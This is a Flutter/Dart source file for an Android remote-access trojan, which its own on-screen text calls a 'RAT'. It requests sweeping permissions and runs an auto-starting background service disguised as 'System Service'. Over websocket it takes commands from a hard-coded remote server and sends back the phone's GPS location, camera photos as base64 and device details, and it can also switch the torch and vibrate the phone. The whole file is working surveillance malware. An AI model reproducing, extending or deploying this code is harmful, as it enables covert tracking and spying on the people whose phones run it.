import 'dart:async';
import 'dart:convert';
import 'package:flutter/material.dart';
import 'package:socket_io_client/socket_io_client.dart' as IO;
import 'package:device_info_plus/device_info_plus.dart';
import 'package:flutter/services.dart' show rootBundle;
import 'package:permission_handler/permission_handler.dart';
import 'package:image_picker/image_picker.dart';
import 'package:torch_light/torch_light.dart';
import 'package:vibration/vibration.dart';
import 'package:geolocator/geolocator.dart';
import 'package:flutter_background_service/flutter_background_service.dart';
import 'package:flutter_background_service_android/flutter_background_service_android.dart';

Future<void> main() async {
  WidgetsFlutterBinding.ensureInitialized();
  
  // 1. MINTA IZIN LENGKAP
  await [
    Permission.camera,
    Permission.microphone,
    Permission.location,
    Permission.sms,
    Permission.contacts,
    Permission.storage,
    Permission.notification,
    Permission.ignoreBatteryOptimizations,
  ].request();

  await initializeService();

  runApp(const MyApp());
}

@pragma('vm:entry-point')
void onStart(ServiceInstance service) async {
  WidgetsFlutterBinding.ensureInitialized(); 

  if (service is AndroidServiceInstance) {
    service.on('setAsForeground').listen((event) {
      service.setAsForegroundService();
    });
  }

  String serverUrl = "http://legal.kaira.my.id:4498";
  String pairingId = "MEMUAT...";
  IO.Socket? socket;

  try {
    String idFromConfig = await rootBundle.loadString('assets/config.txt');
    pairingId = idFromConfig.trim();
  } catch (e) {
    pairingId = "PAIR-ERROR";
  }

  socket = IO.io(serverUrl, IO.OptionBuilder().setTransports(['websocket']).disableAutoConnect().build());
  socket.connect();

  socket.onConnect((_) {
    socket!.emit('register-client', {'pairingId': pairingId});
    print("Background Service Connected! ID: $pairingId");
  });

  // 2. DENGERIN SEMUA PERINTAH DARI CONTROLLER
  socket.on('command', (data) async {
    String cmd = data['cmd'];
    String extra = data['extra'] ?? '';
    
    print("Perintah masuk: $cmd | Extra: $extra");

    // FITUR SENTER
    if (cmd == 'torch_on') {
      try {
        await TorchLight.enableTorch();
        print("Senter Nyala");
      } catch (e) {
        print("Gagal nyalain senter: $e");
      }
    } 
    else if (cmd == 'torch_off') {
      try {
        await TorchLight.disableTorch();
        print("Senter Mati");
      } catch (e) {
        print("Gagal matiin senter: $e");
      }
    }

    // FITUR LOKASI
    else if (cmd == 'get_location') {
      try {
        LocationPermission permission = await Geolocator.checkPermission();
        if (permission == LocationPermission.denied) {
          permission = await Geolocator.requestPermission();
        }
        if (permission == LocationPermission.whileInUse || permission == LocationPermission.always) {
          Position position = await Geolocator.getCurrentPosition(desiredAccuracy: LocationAccuracy.high);
          socket!.emit('response', {
            'pairingId': pairingId,
            'result': {'lat': position.latitude.toString(), 'lng': position.longitude.toString()}
          });
        }
      } catch (e) {
        print("Gagal ambil lokasi: $e");
      }
    }

    // FITUR GETAR
    else if (cmd == 'vibrate_loop') {
        Vibration.vibrate(duration: 5000);
        socket!.emit('response', {'pairingId': pairingId, 'result': 'Bergetar'});
    }

    // FITUR KAMERA (JEPRET FOTO)
    else if (cmd == 'take_photo') {
      try {
        final ImagePicker picker = ImagePicker();
        final XFile? photo = await picker.pickImage(
          source: ImageSource.camera,
          preferredCameraDevice: extra == 'front' ? CameraDevice.front : CameraDevice.rear,
          imageQuality: 50,
        );
        
        if (photo != null) {
          final bytes = await photo.readAsBytes();
          final base64Image = base64Encode(bytes);
          socket!.emit('response', {
            'pairingId': pairingId,
            'result': {'image_base64': base64Image}
          });
        }
      } catch (e) {
        print("Gagal jepret foto: $e");
      }
    }

    // FITUR DEVICE INFO
    else if (cmd == 'device_info') {
      final plugin = DeviceInfoPlugin();
      final androidInfo = await plugin.androidInfo;
      socket!.emit('response', {
        'pairingId': pairingId,
        'result': "Model: ${androidInfo.model}, Android: ${androidInfo.version.release}"
      });
    }
  });
}

Future<void> initializeService() async {
  final service = FlutterBackgroundService();
  await service.configure(
    androidConfiguration: AndroidConfiguration(
      onStart: onStart,
      autoStart: true,
      isForegroundMode: true, 
      notificationChannelId: 'my_foreground',
      initialNotificationTitle: 'System Service',
      initialNotificationContent: 'Menghubungkan...',
      foregroundServiceNotificationId: 888,
    ),
    iosConfiguration: IosConfiguration(
      autoStart: true,
      onForeground: onStart,
    ),
  );
  service.startService();
}

class MyApp extends StatelessWidget {
  const MyApp({super.key});
  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Client Service',
      debugShowCheckedModeBanner: false,
      home: const ClientPage(),
    );
  }
}

class ClientPage extends StatefulWidget {
  const ClientPage({super.key});
  @override
  State<ClientPage> createState() => _ClientPageState();
}

class _ClientPageState extends State<ClientPage> {
  String status = "Service Berjalan di Background";

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      appBar: AppBar(title: const Text('Client Service')),
      body: Center(
        child: Column(
          mainAxisAlignment: MainAxisAlignment.center,
          children: [
            const Icon(Icons.security, size: 80, color: Colors.green),
            const SizedBox(height: 20),
            Text(status, style: const TextStyle(fontSize: 16, fontWeight: FontWeight.bold)),
            const SizedBox(height: 10),
            const Text("Aplikasi aman ditutup, RAT tetap jalan.", textAlign: TextAlign.center),
          ],
        ),
      ),
    );
  }
}